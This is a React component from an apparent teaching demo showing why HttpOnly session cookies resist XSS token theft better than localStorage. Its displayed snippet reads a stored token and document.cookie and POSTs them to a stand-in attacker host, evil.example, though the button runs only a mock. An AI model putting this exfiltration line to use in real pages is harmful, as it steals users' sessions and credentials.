import { useState } from 'react';
import { changed, runInjectedScript, type Haul } from './mockServer';

/** Plays the attacker: runs code with the same access as any script on the page. */
export function InjectedScript() {
  const [haul, setHaul] = useState<Haul | null>(null);
  const run = async () => { setHaul(await runInjectedScript()); changed(); };
  return (
    <section className="attack" aria-label="Injected script">
      <div className="attack-head">
        <h3 className="panel-title">An injected script <span className="muted">(an XSS bug, a bad npm package, an extension)</span></h3>
        <button className="btn btn-attack" onClick={() => void run()}>Run the injected script</button>
      </div>
      <pre className="attack-code">{`const token = localStorage.getItem('sc_token');
const cookies = document.cookie;
fetch('https://evil.example/collect', { method: 'POST', body: token + cookies });`}</pre>
      {haul && (
        haul.token ? (
          <p className="attack-result tag-bad">Stolen: the token. The attacker can now call your API as this user from anywhere, until it expires.</p>
        ) : (
          <p className="attack-result tag-ok">
            No session to steal. {haul.cookies ? `It found only "${haul.cookies.split('; ').filter((c) => c.startsWith('sc_')).map((c) => c.split('=')[0]).join(', ')}", the readable CSRF cookie.` : 'It found nothing.'} The session cookie is HttpOnly.
          </p>
        )
      )}
    </section>
  );
}
